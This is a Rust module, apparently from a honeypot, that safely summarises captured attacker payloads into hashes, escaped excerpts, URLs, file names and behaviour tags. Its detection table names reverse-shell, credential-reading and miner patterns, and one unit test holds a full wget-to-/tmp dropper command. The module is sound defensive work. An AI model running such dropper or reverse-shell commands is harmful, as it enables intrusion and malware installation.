//! Bounded payload capture.
//!
//! INV-NO-DROP: attacker bytes are summarised, never saved as files and never fetched.
//! The only things that leave a session are: length, SHA-256, a printable-ratio, and a
//! *sanitised* excerpt that is safe to paste into a terminal or a JSON log.

use serde::{Serialize, Deserialize};

use crate::config::CaptureCfg;
use crate::sha256;

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct Rec {
    /// bytes seen
    pub len: usize,
    /// sha256 of everything seen (computed incrementally over the capped prefix + tail)
    pub sha256: String,
    pub printable: u8,
    /// escaped excerpt of the head
    pub text: String,
    pub hex: String,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub urls: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<String>,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub hints: Vec<String>,
    /// true when the payload was longer than the capture cap
    pub trunc: bool,
}

/// Build a capture record from attacker bytes. `extra` may hold a tail of a longer
/// stream so the digest still covers head+tail.
pub fn capture(bytes: &[u8], cfg: &CaptureCfg) -> Rec {
    let cap = cfg.head_bytes.max(16);
    let trunc = bytes.len() > cap;
    let head = &bytes[..bytes.len().min(cap)];

    let printable = if head.is_empty() {
        0
    } else {
        let ok = head.iter().filter(|&&c| (0x20..=0x7e).contains(&c) || matches!(c, b'\n' | b'\r' | b'\t')).count();
        ((ok * 100) / head.len()) as u8
    };

    let text = crate::secret::clean_bytes(head, cfg.text_chars);

    let hx_cap = head.len().min(cfg.hex_bytes);
    let mut hex = String::with_capacity(hx_cap * 2);
    for &b in &head[..hx_cap] {
        hex.push(char::from_digit((b >> 4) as u32, 16).unwrap());
        hex.push(char::from_digit((b & 0xf) as u32, 16).unwrap());
    }

    // digest over head + tail so two different 300 KB droppers still differ
    let mut digest_src = Vec::with_capacity(cap * 2);
    digest_src.extend_from_slice(head);
    if trunc {
        let tail_from = bytes.len().saturating_sub(cap);
        digest_src.extend_from_slice(&bytes[tail_from..]);
    }

    Rec {
        len: bytes.len(),
        sha256: sha256::hex(&digest_src),
        printable,
        text,
        hex,
        urls: urls(bytes, cap),
        files: files(bytes),
        hints: hints(bytes),
        trunc,
    }
}

const EXT: &[&str] = &[
    ".sh", ".py", ".pl", ".php", ".jsp", ".asp", ".aspx", ".exe", ".bin", ".elf", ".dat", ".txt",
    ".tar", ".gz", ".zip", ".apk", ".dll", ".ps1", ".vbs", ".jar", ".tmp", ".xdc",
];

fn urls(b: &[u8], cap: usize) -> Vec<String> {
    let s = String::from_utf8_lossy(&b[..b.len().min(cap.max(4096))]);
    let mut out: Vec<String> = Vec::new();
    let low = s.to_ascii_lowercase();
    let mut idx = 0usize;
    while let Some(rel) = low[idx..].find("http") {
        let at = idx + rel;
        let rest = &s[at..];
        let end = rest
            .find(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == '>' || c == '|' || c == ';' || c == '$' || c == '`')
            .unwrap_or(rest.len());
        let u = &rest[..end.min(240)];
        if (u.starts_with("http://") || u.starts_with("https://")) && u.len() > 10 {
            let c = crate::secret::clean(u, 240);
            if !out.contains(&c) {
                out.push(c);
            }
        }
        idx = at + 4;
        if idx >= s.len() || out.len() >= 10 {
            break;
        }
    }
    out
}

fn files(b: &[u8]) -> Vec<String> {
    // Only the head matters for filenames; bound the copy/scan.
    let n = b.len().min(16 * 1024);
    let s = String::from_utf8_lossy(&b[..n]);
    let mut out = Vec::new();
    for tok in s.split(|c: char| c.is_whitespace() || "\"'`;|&()<>=,".contains(c)) {
        if tok.len() < 4 || tok.len() > 120 {
            continue;
        }
        let lt = tok.to_ascii_lowercase();
        if EXT.iter().any(|e| lt.ends_with(e)) && !out.iter().any(|o: &String| o == tok) {
            out.push(crate::secret::clean(tok, 120));
        }
        if out.len() >= 12 {
            break;
        }
    }
    out
}

/// Behavioural hints — what the attacker *intended*. Never acted upon.
fn hints(b: &[u8]) -> Vec<String> {
    // Bound the copy/scan (attacker payloads can be large).
    let n = b.len().min(16 * 1024);
    let s = String::from_utf8_lossy(&b[..n]).to_ascii_lowercase();
    let mut h = Vec::new();
    let table: &[(&str, &str)] = &[
        ("wget ", "fetch-via-wget"),
        ("curl ", "fetch-via-curl"),
        ("tftp", "fetch-via-tftp"),
        ("/tmp/", "stage-in-tmp"),
        ("chmod +x", "make-executable"),
        ("busybox", "busybox-toolbox"),
        ("nohup", "persist-background"),
        ("crontab", "cron-persistence"),
        ("authorized_keys", "ssh-key-backdoor"),
        ("useradd", "create-user"),
        ("echo ", "shell-redirect"),
        ("nc -", "reverse-shell"),
        ("/dev/tcp", "reverse-shell"),
        ("bash -i", "reverse-shell"),
        ("python -c", "script-exec"),
        ("perl -e", "script-exec"),
        ("xmrig", "crypto-miner"),
        ("kworker", "miner-disguise"),
        ("minerd", "crypto-miner"),
        (".b.ns.", "mirai-variant"),
        ("enable", "router-enable"),
        ("systemctl", "service-manipulation"),
        ("iptables -f", "firewall-flush"),
        ("killall", "competitor-kill"),
        ("pkill", "competitor-kill"),
        ("shadow", "passwd-hash-read"),
    ];
    for (needle, tag) in table {
        if s.contains(needle) && !h.iter().any(|x| x == tag) {
            h.push((*tag).to_string());
        }
    }
    h.sort();
    h.dedup();
    h.truncate(10);
    h
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cfg() -> CaptureCfg {
        CaptureCfg::default()
    }

    #[test]
    fn summarises_a_dropper_without_touching_it() {
        let p = b"busybox wget http://198.51.100.7/bins/x86_64.xdc -O /tmp/x && chmod +x /tmp/x && /tmp/x mips";
        let r = capture(p, &cfg());
        assert_eq!(r.len, p.len());
        assert_eq!(r.urls.len(), 1);
        assert!(r.urls[0].starts_with("http://198.51.100.7/"));
        assert!(r.files.iter().any(|f| f.ends_with(".xdc")));
        assert!(r.hints.iter().any(|x| x == "fetch-via-wget"));
        assert!(r.hints.iter().any(|x| x == "make-executable"));
        assert!(!r.trunc);
        assert_eq!(r.sha256.len(), 64);
    }

    #[test]
    fn caps_and_flags_truncation() {
        let big = vec![0u8; 5_000_000];
        let r = capture(&big, &cfg());
        assert!(r.trunc);
        assert_eq!(r.hex.len(), cfg().hex_bytes * 2);
        assert!(r.text.len() <= cfg().text_chars + 4);
        assert_eq!(r.printable, 0);
    }

    #[test]
    fn escapes_binary_safely() {
        let r = capture(&[0x1b, 0x00, b'A', 0xff, b'B'], &cfg());
        assert!(!r.text.contains('\u{1b}'));
        assert!(!r.text.contains('\0'));
        assert_eq!(r.text, "..A.B");
    }
}
